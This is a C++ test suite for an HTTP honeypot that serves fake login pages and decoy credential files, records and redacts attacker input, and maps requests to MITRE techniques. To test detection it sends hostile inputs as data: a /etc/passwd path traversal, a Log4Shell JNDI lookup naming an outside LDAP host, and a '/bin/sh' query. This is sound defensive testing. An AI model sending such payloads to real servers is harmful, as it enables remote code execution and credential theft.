// End to end tests against the HTTP honeypot, driven with a real HTTP client.

#include <arapuca/core/config.hpp>
#include <arapuca/core/event_bus.hpp>
#include <arapuca/core/limits.hpp>
#include <arapuca/core/persona_state.hpp>
#include <arapuca/enrich/geoip.hpp>
#include <arapuca/enrich/mitre_mapper.hpp>
#include <arapuca/http/http_service.hpp>

#include <httplib.h>

#include <gtest/gtest.h>

#include <algorithm>
#include <array>
#include <chrono>
#include <string>
#include <vector>

namespace {

using arapuca::core::Event;
using arapuca::core::EventBus;
using arapuca::core::EventType;
using namespace std::chrono_literals;

class Honeypot {
public:
    /// A max_sessions of zero keeps the configured default; a test that
    /// wants a low global cap passes one. `ssh_hostname` names the host the
    /// sensor impersonates, for the error pages and the decoys; empty keeps
    /// the shipped one.
    explicit Honeypot(std::size_t max_sessions = 0,
                      const std::string& ssh_hostname = "",
                      std::shared_ptr<arapuca::core::PersonaState> persona_state = nullptr) {
        config_.sensor_name = "arapuca-itest";
        config_.http.port = 0;
        config_.http.max_body_recorded = 2048;
        config_.http.server_header = "Apache/2.4.52 (Ubuntu)";
        if (!ssh_hostname.empty()) {
            config_.ssh.hostname = ssh_hostname;
        }
        if (max_sessions != 0) {
            config_.http.max_sessions = max_sessions;
        }

        mitre_ = arapuca::enrich::MitreMapper::from_file(std::string(ARAPUCA_CONFIG_DIR) +
                                                         "/mitre.yaml");

        arapuca::http::HttpDependencies deps;
        deps.config = &config_;
        deps.bus = &bus_;
        deps.mitre = &mitre_;
        deps.geo = &geo_;
        deps.persona_state = std::move(persona_state);

        service_ = std::make_unique<arapuca::http::HttpService>(deps);
        service_->start();
    }

    Honeypot(const Honeypot&) = delete;
    Honeypot& operator=(const Honeypot&) = delete;
    Honeypot(Honeypot&&) = delete;
    Honeypot& operator=(Honeypot&&) = delete;

    ~Honeypot() {
        service_->stop();
    }

    [[nodiscard]] std::uint16_t port() const {
        return service_->port();
    }

    [[nodiscard]] arapuca::http::HttpRejections rejections() const {
        return service_->rejections();
    }

    std::vector<Event> events() {
        std::vector<Event> out;
        for (int i = 0; i < 20 && out.empty(); ++i) {
            bus_.consume(out, 256, 25ms);
        }
        bus_.consume(out, 256, 25ms);
        return out;
    }

    static std::vector<Event> of_type(const std::vector<Event>& events, EventType type) {
        std::vector<Event> out;
        std::copy_if(
            events.begin(), events.end(), std::back_inserter(out), [type](const Event& event) {
                return event.type == type;
            });
        return out;
    }

private:
    arapuca::core::Config config_;
    EventBus bus_{4096};
    arapuca::enrich::MitreMapper mitre_;
    arapuca::enrich::GeoIp geo_;
    std::unique_ptr<arapuca::http::HttpService> service_;
};

httplib::Client client_for(std::uint16_t port) {
    httplib::Client client("127.0.0.1", port);
    client.set_connection_timeout(2, 0);
    client.set_read_timeout(2, 0);
    return client;
}

TEST(HttpServer, BindsAnEphemeralPort) {
    const Honeypot honeypot;
    EXPECT_GT(honeypot.port(), 0);
}

TEST(HttpServer, AdminPanelServesALoginForm) {
    const Honeypot honeypot;
    auto client = client_for(honeypot.port());

    for (const auto* path : {"/", "/admin", "/wp-login.php", "/phpmyadmin"}) {
        const auto response = client.Get(path);
        ASSERT_TRUE(response) << path;
        EXPECT_EQ(200, response->status) << path;
        EXPECT_NE(std::string::npos, response->body.find("<form method=\"post\">")) << path;
        EXPECT_NE(std::string::npos, response->body.find("password")) << path;
    }
}

TEST(HttpServer, ServerHeaderIsTheConfiguredLie) {
    const Honeypot honeypot;
    auto client = client_for(honeypot.port());
    const auto response = client.Get("/");
    ASSERT_TRUE(response);
    EXPECT_EQ("Apache/2.4.52 (Ubuntu)", response->get_header_value("Server"));
}

// The product of the HTTP side.
TEST(HttpServer, LoginAttemptIsRecordedWithCredentials) {
    Honeypot honeypot;
    auto client = client_for(honeypot.port());

    const auto response = client.Post("/admin",
                                      "username=administrator&password=P%40ssw0rd%21",
                                      "application/x-www-form-urlencoded");
    ASSERT_TRUE(response);
    EXPECT_EQ(200, response->status);
    EXPECT_NE(std::string::npos, response->body.find("Invalid username or password"));

    const auto attempts = Honeypot::of_type(honeypot.events(), EventType::HttpLoginAttempt);
    ASSERT_FALSE(attempts.empty());
    EXPECT_EQ("administrator", attempts.front().detail.at("username").get<std::string>());
    EXPECT_EQ("[redacted]", attempts.front().detail.at("password").get<std::string>());
    EXPECT_EQ("/admin", attempts.front().detail.at("path").get<std::string>());
    ASSERT_TRUE(attempts.front().mitre.has_value());
    EXPECT_EQ("T1110", attempts.front().mitre.value_or(arapuca::core::Mitre{}).technique_id);
}

TEST(HttpServer, LoginAlwaysFails) {
    const Honeypot honeypot;
    auto client = client_for(honeypot.port());
    for (const auto* body :
         {"username=admin&password=admin", "username=root&password=root", "username=&password="}) {
        const auto response = client.Post("/login", body, "application/x-www-form-urlencoded");
        ASSERT_TRUE(response);
        EXPECT_NE(std::string::npos, response->body.find("Invalid username or password"));
    }
}

TEST(HttpServer, DecoyFilesAreServedAndFlagged) {
    Honeypot honeypot;
    auto client = client_for(honeypot.port());

    const auto response = client.Get("/.env");
    ASSERT_TRUE(response);
    EXPECT_EQ(200, response->status);
    EXPECT_NE(std::string::npos, response->body.find("DB_PASSWORD"));

    const auto requests = Honeypot::of_type(honeypot.events(), EventType::HttpRequest);
    ASSERT_FALSE(requests.empty());
    EXPECT_EQ("env", requests.front().detail.at("decoy").get<std::string>());
    EXPECT_EQ(200, requests.front().detail.at("status").get<int>());
    // Reading credentials out of a file is exactly T1552.001.
    ASSERT_TRUE(requests.front().mitre.has_value());
    EXPECT_EQ("T1552.001", requests.front().mitre.value_or(arapuca::core::Mitre{}).technique_id);
}

TEST(HttpServer, SeveralDecoysAnswer) {
    const Honeypot honeypot;
    auto client = client_for(honeypot.port());
    for (const auto* path : {"/.git/config",
                             "/backup.sql",
                             "/wp-config.php",
                             "/.aws/credentials",
                             "/docker-compose.yml"}) {
        const auto response = client.Get(path);
        ASSERT_TRUE(response) << path;
        EXPECT_EQ(200, response->status) << path;
        EXPECT_FALSE(response->body.empty()) << path;
    }
}

// The Host header is attacker text. The HTTP library already refuses '<',
// but quotes, '&' and parentheses pass its check; printed raw they could
// break out of an attribute. Only host name characters reach the page.
TEST(HttpServer, The404PageKeepsOnlyHostNameCharacters) {
    const Honeypot honeypot;
    auto client = client_for(honeypot.port());

    const auto response =
        client.Get("/nothing/here", httplib::Headers{{"Host", "a'b&c(d).example:80"}});
    ASSERT_TRUE(response);
    EXPECT_EQ(404, response->status);
    EXPECT_EQ(std::string::npos, response->body.find("a'b"));
    // The port rides in the Host header is stripped: the page prints the
    // host and the bound port separately, never "example:80 Port <bound>".
    EXPECT_NE(std::string::npos, response->body.find("abcd.example"));
    EXPECT_EQ(std::string::npos, response->body.find("abcd.example:80"));
    EXPECT_NE(std::string::npos, response->body.find("Port " + std::to_string(honeypot.port())));
}

// The error pages used to answer "Port 80" on a service listening on 8080
// (and, in the tests, on an ephemeral port). They now print the bound port
// and the configured server header, on both the routed and the error
// handler paths.
TEST(HttpServer, ErrorPagesShowTheBoundPort) {
    const Honeypot honeypot;
    auto client = client_for(honeypot.port());
    const std::string port = "Port " + std::to_string(honeypot.port());

    const auto not_found = client.Get("/nothing/here");
    ASSERT_TRUE(not_found);
    EXPECT_EQ(404, not_found->status);
    EXPECT_NE(std::string::npos, not_found->body.find("Apache/2.4.52 (Ubuntu) Server at"));
    EXPECT_NE(std::string::npos, not_found->body.find(port));
    EXPECT_EQ(std::string::npos, not_found->body.find("Port 80"));

    const auto put = client.Put("/login", "x", "text/plain");
    ASSERT_TRUE(put);
    EXPECT_EQ(405, put->status);
    EXPECT_NE(std::string::npos, put->body.find(port));
    EXPECT_EQ(std::string::npos, put->body.find("Port 80"));

    httplib::Request request;
    request.method = "PROPFIND";
    request.path = "/webdav/";
    const auto unrouted = client.send(request);
    ASSERT_TRUE(unrouted);
    EXPECT_EQ(405, unrouted->status);
    EXPECT_NE(std::string::npos, unrouted->body.find(port));
    EXPECT_EQ(std::string::npos, unrouted->body.find("Port 80"));
}

// The error pages and the server-status decoy name the host the sensor
// impersonates, from ssh.hostname, not the shipped literal.
TEST(HttpServer, ErrorPagesAndDecoysNameTheConfiguredHost) {
    const Honeypot honeypot(0, "srv-au-01");
    auto client = client_for(honeypot.port());

    const auto status = client.Get("/server-status");
    ASSERT_TRUE(status);
    EXPECT_EQ(200, status->status);
    EXPECT_NE(std::string::npos, status->body.find("Apache Server Status for srv-au-01"));

    // A Host header that strips to nothing: the 404 falls back to the
    // configured host rather than the shipped one.
    const auto not_found = client.Get("/nothing/here", httplib::Headers{{"Host", "!!!"}});
    ASSERT_TRUE(not_found);
    EXPECT_EQ(404, not_found->status);
    EXPECT_NE(std::string::npos, not_found->body.find("srv-au-01"));
    EXPECT_EQ(std::string::npos, not_found->body.find("srv-web-03"));
}

TEST(HttpServer, UnknownPathGetsAPlausible404) {
    Honeypot honeypot;
    auto client = client_for(honeypot.port());

    const auto response = client.Get("/nothing/here");
    ASSERT_TRUE(response);
    EXPECT_EQ(404, response->status);
    EXPECT_NE(std::string::npos, response->body.find("404 Not Found"));
    EXPECT_NE(std::string::npos, response->body.find("Apache/2.4.52"));

    const auto requests = Honeypot::of_type(honeypot.events(), EventType::HttpRequest);
    ASSERT_EQ(1U, requests.size());
    EXPECT_EQ(404, requests.front().detail.at("status").get<int>());
    EXPECT_FALSE(requests.front().detail.contains("decoy"));
    // The configured port is 0 in the tests; the event names the bound one.
    EXPECT_EQ(honeypot.port(), requests.front().dst_port);
}

TEST(HttpServer, LimitsConcurrentConnectionsFromOneAddress) {
    const Honeypot honeypot;
    std::array<std::unique_ptr<httplib::Client>, arapuca::limits::kMaxHttpConnectionsPerIp> active;
    for (auto& client : active) {
        client = std::make_unique<httplib::Client>("127.0.0.1", honeypot.port());
        client->set_keep_alive(true);
        client->set_read_timeout(2, 0);
        ASSERT_TRUE(client->Get("/"));
        ASSERT_NE(0U, client->is_socket_open());
    }

    auto refused = client_for(honeypot.port());
    EXPECT_FALSE(refused.Get("/"));
    EXPECT_EQ(1U, honeypot.rejections().refused_connections);
}

// The per address cap is eight, so two held connections from one address
// are fine; the global cap is what refuses the third. It is counted
// separately, so the lifecycle event can tell a botnet from one address.
TEST(HttpServer, LimitsConcurrentSessionsGlobally) {
    const Honeypot honeypot(2);
    std::array<std::unique_ptr<httplib::Client>, 2> active;
    for (auto& client : active) {
        client = std::make_unique<httplib::Client>("127.0.0.1", honeypot.port());
        client->set_keep_alive(true);
        client->set_read_timeout(2, 0);
        ASSERT_TRUE(client->Get("/"));
        ASSERT_NE(0U, client->is_socket_open());
    }

    auto refused = client_for(honeypot.port());
    EXPECT_FALSE(refused.Get("/"));
    EXPECT_EQ(1U, honeypot.rejections().refused_sessions);
    EXPECT_EQ(0U, honeypot.rejections().refused_connections);
}

TEST(HttpServer, LimitsRequestsFromOneAddress) {
    Honeypot honeypot;
    auto client = client_for(honeypot.port());
    for (int i = 0; i < 60; ++i) {
        const auto response = client.Get("/nothing/here");
        ASSERT_TRUE(response);
        ASSERT_EQ(404, response->status);
    }

    const auto response = client.Get("/nothing/here");
    ASSERT_TRUE(response);
    EXPECT_EQ(429, response->status);
    EXPECT_EQ(1U, honeypot.rejections().rate_limited);
    // The refused request is counted, not recorded.
    EXPECT_EQ(60U, Honeypot::of_type(honeypot.events(), EventType::HttpRequest).size());
}

// The catch all has to record as much as a decoy hit does. Which file a
// scanner asks for is the signal, whether or not we have one to give it.
TEST(HttpServer, EverythingIsRecordedIncludingMisses) {
    Honeypot honeypot;
    auto client = client_for(honeypot.port());

    const httplib::Headers headers = {
        {"User-Agent", "Mozilla/5.0 (compatible; Nmap Scripting Engine)"},
        {"X-Forwarded-For", "10.0.0.9"}};
    const auto response = client.Get("/cgi-bin/../../../etc/passwd", headers);
    ASSERT_TRUE(response);

    const auto requests = Honeypot::of_type(honeypot.events(), EventType::HttpRequest);
    ASSERT_FALSE(requests.empty());
    const auto& detail = requests.front().detail;
    EXPECT_NE(std::string::npos, detail.at("path").get<std::string>().find("etc/passwd"));
    EXPECT_NE(std::string::npos, detail.at("user_agent").get<std::string>().find("Nmap"));
    EXPECT_EQ("10.0.0.9", detail.at("headers").at("X-Forwarded-For").get<std::string>());
}

TEST(HttpServer, PostBodyIsRecordedAndBounded) {
    Honeypot honeypot;
    auto client = client_for(honeypot.port());

    const std::string body(10000, 'A');
    const auto response = client.Post("/upload", body, "application/octet-stream");
    ASSERT_TRUE(response);

    const auto requests = Honeypot::of_type(honeypot.events(), EventType::HttpRequest);
    ASSERT_FALSE(requests.empty());
    const auto& detail = requests.front().detail;
    EXPECT_EQ(10000U, detail.at("body_bytes").get<std::size_t>());
    EXPECT_LE(detail.at("body").get<std::string>().size(), 2048U);
    EXPECT_TRUE(detail.at("body_truncated").get<bool>());
}

// The mapper saw only the path. An exploit in the query, in a JSON body
// that is never stored, or a scanner known by its user agent went unmapped.
TEST(HttpServer, TheQueryBodyAndUserAgentAreMappedToo) {
    Honeypot honeypot;
    auto client = client_for(honeypot.port());

    (void)client.Get("/index.php?s=/bin/sh");
    (void)client.Post("/api", R"({"q":"${jndi:ldap://203.0.113.5/a}"})", "application/json");
    (void)client.Get("/", httplib::Headers{{"User-Agent", "Mozilla/5.0 zgrab/0.x"}});

    const auto requests = Honeypot::of_type(honeypot.events(), EventType::HttpRequest);
    ASSERT_EQ(3U, requests.size());
    std::vector<std::string> techniques;
    for (const auto& request : requests) {
        ASSERT_TRUE(request.mitre.has_value()) << request.detail.dump();
        techniques.push_back(request.mitre.value_or(arapuca::core::Mitre{}).technique_id);
    }
    EXPECT_EQ((std::vector<std::string>{"T1190", "T1190", "T1595.002"}), techniques);
    // The JSON body is still stored redacted: only the technique came out.
    EXPECT_EQ("[redacted]", requests[1].detail.at("body").get<std::string>());
}

TEST(HttpServer, AuthorizationHeaderIsRedacted) {
    Honeypot honeypot;
    auto client = client_for(honeypot.port());

    const httplib::Headers headers = {{"Authorization", "Bearer ey.secret.value"}};
    (void)client.Get("/admin", headers);

    const auto requests = Honeypot::of_type(honeypot.events(), EventType::HttpRequest);
    ASSERT_FALSE(requests.empty());
    const std::string dumped = requests.front().detail.dump();
    EXPECT_EQ(std::string::npos, dumped.find("ey.secret.value"));
    EXPECT_NE(std::string::npos, dumped.find("[redacted]"));
}

TEST(HttpServer, UnusualMethodsAreAnsweredAndRecorded) {
    Honeypot honeypot;
    auto client = client_for(honeypot.port());

    (void)client.Put("/api/x", "{}", "application/json");
    (void)client.Delete("/api/x");
    (void)client.Options("/");

    const auto requests = Honeypot::of_type(honeypot.events(), EventType::HttpRequest);
    EXPECT_GE(requests.size(), 2U);
}

// No route exists for these, so only the error handler sees them. A routed
// miss must still be recorded exactly once.
TEST(HttpServer, UnroutedMethodsAreRecordedOnce) {
    Honeypot honeypot;
    auto client = client_for(honeypot.port());

    for (const char* method : {"PROPFIND", "TRACE"}) {
        httplib::Request request;
        request.method = method;
        request.path = "/webdav/";
        ASSERT_TRUE(client.send(request)) << method;
    }
    ASSERT_TRUE(client.Get("/missing"));

    const auto requests = Honeypot::of_type(honeypot.events(), EventType::HttpRequest);
    ASSERT_EQ(3U, requests.size());
    EXPECT_EQ("PROPFIND", requests.at(0).detail.at("method").get<std::string>());
    EXPECT_EQ("TRACE", requests.at(1).detail.at("method").get<std::string>());
    EXPECT_EQ(404, requests.at(2).detail.at("status").get<int>());
}

// cpp-httplib answers an unknown method before pre-routing runs, so the error
// handler has to charge it to the same per-address budget a GET uses.
TEST(HttpServer, UnroutedRequestsShareTheRateLimit) {
    Honeypot honeypot;
    auto client = client_for(honeypot.port());
    // Spend the bucket until the limiter answers, so a slow machine refilling
    // a token mid loop cannot let the next request through.
    int status = 0;
    std::size_t recorded = 0;
    for (int i = 0; i < 200 && status != 429; ++i) {
        const auto response = client.Get("/nothing/here");
        ASSERT_TRUE(response);
        status = response->status;
        recorded += status == 404 ? 1 : 0;
    }
    ASSERT_EQ(429, status);
    const auto limited = honeypot.rejections().rate_limited;

    httplib::Request request;
    request.method = "PROPFIND";
    request.path = "/webdav/";
    ASSERT_TRUE(client.send(request));

    EXPECT_EQ(limited + 1, honeypot.rejections().rate_limited);
    EXPECT_EQ(recorded, Honeypot::of_type(honeypot.events(), EventType::HttpRequest).size());
}

TEST(HttpServer, ConcurrentScannersAreAllServed) {
    Honeypot honeypot;
    std::atomic<int> ok{0};
    std::vector<std::thread> threads;

    threads.reserve(6);
    for (int i = 0; i < 6; ++i) {
        threads.emplace_back([&honeypot, &ok] {
            auto client = client_for(honeypot.port());
            const auto response = client.Get("/.env");
            if (response && response->status == 200) {
                ++ok;
            }
        });
    }
    for (auto& thread : threads) {
        thread.join();
    }
    EXPECT_EQ(6, ok.load());
}

// --- found by the 7 December 2026 audit -------------------------------------

TEST(HttpServer, UnsupportedMethodsGetA405WithAllow) {
    const Honeypot honeypot;
    auto client = client_for(honeypot.port());
    for (const char* method : {"PROPFIND", "TRACE"}) {
        httplib::Request request;
        request.method = method;
        request.path = "/webdav/";
        const auto response = client.send(request);
        ASSERT_TRUE(response) << method;
        EXPECT_EQ(405, response->status) << method;
        EXPECT_FALSE(response->get_header_value("Allow").empty()) << method;
    }
    const auto put = client.Put("/login", "x", "text/plain");
    ASSERT_TRUE(put);
    EXPECT_EQ(405, put->status);
}

// The form fields real products use, a JSON body and HTTP Basic all count as
// a login, and the login shares the session id of the request carrying it.
TEST(HttpServer, LoginsAreReadFromTheFieldsRealProductsUse) {
    Honeypot honeypot;
    auto client = client_for(honeypot.port());

    ASSERT_TRUE(
        client.Post("/wp-login.php", "log=wpadmin&pwd=x", "application/x-www-form-urlencoded"));
    ASSERT_TRUE(client.Post(
        "/phpmyadmin/", "pma_username=pma&pma_password=x", "application/x-www-form-urlencoded"));
    ASSERT_TRUE(client.Post(
        "/admin/login", R"({"email":"ops@example.invalid","password":"x"})", "application/json"));
    // "tomcat:s3cret" in base64.
    const auto manager = client.Get(
        "/manager/html", httplib::Headers{{"Authorization", "Basic dG9tY2F0OnMzY3JldA=="}});
    ASSERT_TRUE(manager);
    EXPECT_EQ(401, manager->status);
    EXPECT_NE(std::string::npos, manager->get_header_value("WWW-Authenticate").find("Basic"));

    const auto events = honeypot.events();
    const auto attempts = Honeypot::of_type(events, EventType::HttpLoginAttempt);
    ASSERT_EQ(4U, attempts.size());
    EXPECT_EQ("wpadmin", attempts.at(0).detail.at("username").get<std::string>());
    EXPECT_EQ("form", attempts.at(0).detail.at("credential_source").get<std::string>());
    EXPECT_EQ("pma", attempts.at(1).detail.at("username").get<std::string>());
    EXPECT_EQ("ops@example.invalid", attempts.at(2).detail.at("username").get<std::string>());
    EXPECT_EQ("json", attempts.at(2).detail.at("credential_source").get<std::string>());
    EXPECT_EQ("tomcat", attempts.at(3).detail.at("username").get<std::string>());
    EXPECT_EQ("basic", attempts.at(3).detail.at("credential_source").get<std::string>());
    for (const auto& attempt : attempts) {
        EXPECT_EQ("[redacted]", attempt.detail.at("password").get<std::string>());
        EXPECT_EQ(std::string::npos, attempt.detail.dump().find("s3cret"));
    }

    const auto requests = Honeypot::of_type(events, EventType::HttpRequest);
    ASSERT_FALSE(requests.empty());
    EXPECT_EQ(requests.front().session_id, attempts.front().session_id);
}

// The library refused url-encoded bodies over 8 KiB, so a padded login was
// a 413 and its credentials were lost.
TEST(HttpServer, ALargeLoginPostIsStillALogin) {
    Honeypot honeypot;
    auto client = client_for(honeypot.port());
    const std::string body = "username=padded&password=x&pad=" + std::string(20000, 'a');
    const auto response = client.Post("/login", body, "application/x-www-form-urlencoded");
    ASSERT_TRUE(response);
    EXPECT_EQ(200, response->status);
    const auto attempts = Honeypot::of_type(honeypot.events(), EventType::HttpLoginAttempt);
    ASSERT_EQ(1U, attempts.size());
    EXPECT_EQ("padded", attempts.front().detail.at("username").get<std::string>());
}

TEST(HttpServer, ABodyOverTheReadCapIsA413) {
    const Honeypot honeypot;
    auto client = client_for(honeypot.port());
    const std::string body(arapuca::limits::kMaxHttpBodyRead + 1, 'a');
    const auto response = client.Post("/upload", body, "application/octet-stream");
    ASSERT_TRUE(response);
    EXPECT_EQ(413, response->status);
}

// The query field is the query string only; a form body no longer shows up
// in it as if it had been sent in the URL.
TEST(HttpServer, TheQueryIsTheQueryStringOnly) {
    Honeypot honeypot;
    auto client = client_for(honeypot.port());
    ASSERT_TRUE(
        client.Post("/search?q=1&token=abc", "field=body", "application/x-www-form-urlencoded"));
    const auto requests = Honeypot::of_type(honeypot.events(), EventType::HttpRequest);
    ASSERT_EQ(1U, requests.size());
    const auto query = requests.front().detail.at("query").get<std::string>();
    EXPECT_EQ("q=1&token=[redacted]", query);
}

TEST(HttpServer, ServerStatusCountsTheRequestsItServed) {
    const Honeypot honeypot;
    auto client = client_for(honeypot.port());
    const auto first = client.Get("/server-status");
    const auto second = client.Get("/server-status");
    ASSERT_TRUE(first);
    ASSERT_TRUE(second);
    EXPECT_NE(first->body, second->body);
    EXPECT_NE(std::string::npos, second->body.find("Server Version: Apache/2.4.52 (Ubuntu)"));
    EXPECT_NE(std::string::npos, second->body.find("Total accesses: 184223"));
}

// Across a restart the access count does not go backwards: the second
// process serves its first request and the total is still the one the
// first process left, not the shipped base plus one.
TEST(HttpServer, ServerStatusAccessesSurviveARestart) {
    auto state = std::make_shared<arapuca::core::PersonaState>();
    {
        const Honeypot honeypot(0, "", state);
        auto client = client_for(honeypot.port());
        ASSERT_TRUE(client.Get("/server-status"));
        const auto second = client.Get("/server-status");
        ASSERT_TRUE(second);
        EXPECT_NE(std::string::npos, second->body.find("Total accesses: 184223"));
    }
    {
        const Honeypot honeypot(0, "", state);
        auto client = client_for(honeypot.port());
        const auto first = client.Get("/server-status");
        ASSERT_TRUE(first);
        EXPECT_EQ(std::string::npos, first->body.find("Total accesses: 184222")) << first->body;
        EXPECT_NE(std::string::npos, first->body.find("Total accesses: 18422")) << first->body;
        // The host has been up days, not since this process started.
        const auto at = first->body.find("Server uptime: ");
        ASSERT_NE(std::string::npos, at) << first->body;
        EXPECT_GE(std::stoll(first->body.substr(at + 15)), 443642);
    }
}

}  // namespace
